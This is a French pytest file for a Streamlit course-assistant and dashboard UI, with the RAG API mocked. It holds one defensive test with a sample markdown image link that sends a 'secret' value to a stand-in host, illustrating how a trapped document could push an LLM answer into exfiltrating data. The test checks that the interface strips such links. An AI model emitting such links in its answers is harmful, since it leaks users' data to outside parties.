"""Onglets « Assistant du cours » et « Tableau de bord » : l'API est simulée, ni Ollama ni RAG requis."""
import json
from pathlib import Path

import httpx
import pytest

pytest.importorskip("streamlit")
from streamlit.testing.v1 import AppTest  # noqa: E402

from ui import assistant, client, tableau_de_bord  # noqa: E402

RACINE = Path(__file__).resolve().parents[1]
STATS = {"collection": "cours", "chunks": 139, "modele_llm": "qwen2.5:3b", "local": True}


def reponse_rag(texte="Le mode JSON garantit un JSON parsable.", hors=False, citations=None):
    return {"answer": {"reponse": texte, "hors_corpus": hors, "confiance": 0.9,
                       "citations": [] if hors else (citations or [
                           {"source": "cours.md", "section": "2.2", "extrait": "un JSON parsable"}])},
            "sources": [{"source": "cours.md", "section": "2.2", "score": 0.74}],
            "llm_appele": True, "citations_rejetees": 0, "latence_s": 1.0}


def session(ask=None, statut=200, stats=200):
    def repondre(requete: httpx.Request) -> httpx.Response:
        chemin = requete.url.path
        if chemin == "/v1/health":
            return httpx.Response(200, json={"status": "OK", "model": "faux"})
        if chemin == "/v1/predict":
            return httpx.Response(200, json={"label": "NEGATIVE", "score": 0.8, "text": ""})
        if chemin == "/v1/rag/stats":
            return httpx.Response(stats, json=STATS if stats == 200 else {})
        return httpx.Response(statut, json=ask or reponse_rag())
    return httpx.Client(base_url="http://api", transport=httpx.MockTransport(repondre))


def page(monkeypatch, **options):
    monkeypatch.setattr(client, "creer_session", lambda: session(**options))
    return AppTest.from_file(str(RACINE / "ui" / "app.py"), default_timeout=30).run()


def demander(p, question="Que garantit le mode JSON ?"):
    p.text_input[0].input(question)
    return p.button[1].click().run()


def textes(p):
    return " ".join(m.value for m in p.markdown)


def test_reponse_citee(monkeypatch):
    p = demander(page(monkeypatch))
    assert not p.exception and "JSON parsable" in textes(p) and not p.warning


def test_abstention_signalee(monkeypatch):
    p = demander(page(monkeypatch, ask=reponse_rag("Je ne sais pas.", hors=True)))
    assert "s'abstient" in p.warning[0].value


def test_api_sans_rag(monkeypatch):
    p = page(monkeypatch, stats=404)
    assert not p.exception and client.RAG_ABSENT in [i.value for i in p.info]
    assert not p.text_input  # pas de champ de saisie qui ne servirait à rien


def test_erreurs_lisibles():
    assert client.interroger_cours(session(), "ok").message == client.QUESTION_REFUSEE
    assert client.interroger_cours(session(statut=422), "question").message == client.QUESTION_REFUSEE
    ollama = reponse_rag("Réponse indisponible (APIConnectionError).", hors=True)
    assert client.interroger_cours(session(ask=ollama), "question").message == client.OLLAMA_ARRETE


def test_image_distante_neutralisee():
    """Un document piégé ne doit pas faire charger une image : elle enverrait des données dehors."""
    assert "![" not in assistant.brut("![x](https://exemple.tld/?q=secret)")
    assert "](" not in assistant.brut("[cliquez](https://exemple.tld)")


def test_tableau_compte_les_avis_de_la_session(monkeypatch):
    p = page(monkeypatch)
    p.text_area[0].input("Produit cassé").run()
    p.button[0].click().run()
    assert not p.exception
    assert {m.label: m.value for m in p.metric}["Négatifs"] == "1"


def test_tableau_sans_donnees(monkeypatch):
    monkeypatch.setattr(tableau_de_bord, "charger", lambda: None)
    p = page(monkeypatch)
    assert not p.exception and any("exporter_tableau_de_bord" in i.value for i in p.info)


def test_export_coherent_avec_le_depot():
    """Le tableau de bord ne doit pas afficher un autre modèle que celui du dépôt."""
    donnees = tableau_de_bord.charger()
    assert donnees["modele"] == json.loads((RACINE / "models" / "metrics.json").read_text(encoding="utf-8")), \
        "relancez python scripts/exporter_tableau_de_bord.py"
    champions = [e for e in donnees["essais"] if e["champion"]]
    assert len(champions) == 1 and champions[0]["f1_macro"] == donnees["modele"]["f1_macro"]
